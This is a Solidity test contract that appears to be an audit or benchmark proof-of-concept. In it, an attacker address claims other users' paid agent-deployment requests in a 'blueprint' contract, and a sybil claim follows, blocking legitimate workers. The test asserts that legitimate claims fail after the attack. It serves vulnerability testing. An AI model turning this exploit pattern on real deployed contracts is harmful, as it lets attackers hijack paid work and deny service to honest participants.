// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L02_r1 is ExhibitHarness {
    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApprove(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(address user, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }

    function _sybilClaim(address user) private {
        bytes32 pid = keccak256("project-sybil");
        bytes32 req = _createPaidRequest(user, pid);
        vm.prank(address(0xA77AC2));
        blueprint.submitDeploymentRequest(pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        _fundAndApprove(user);
        _configurePayments();

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 req1 = _createPaidRequest(user, pid1);
        bytes32 req2 = _createPaidRequest(user, pid2);

        address legitWorker = address(0x1234);
        vm.startPrank(legitWorker);
        bool okBefore = _probe(
            "workerClaimsFreshRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit claim before failed");

        address attacker = address(0xA77AC);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        _sybilClaim(user);

        address legitWorker2 = address(0x5678);
        vm.startPrank(legitWorker2);
        bool okAfter = _probe(
            "workerClaimsFreshRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "legit claim after attack succeeded");
    }
}
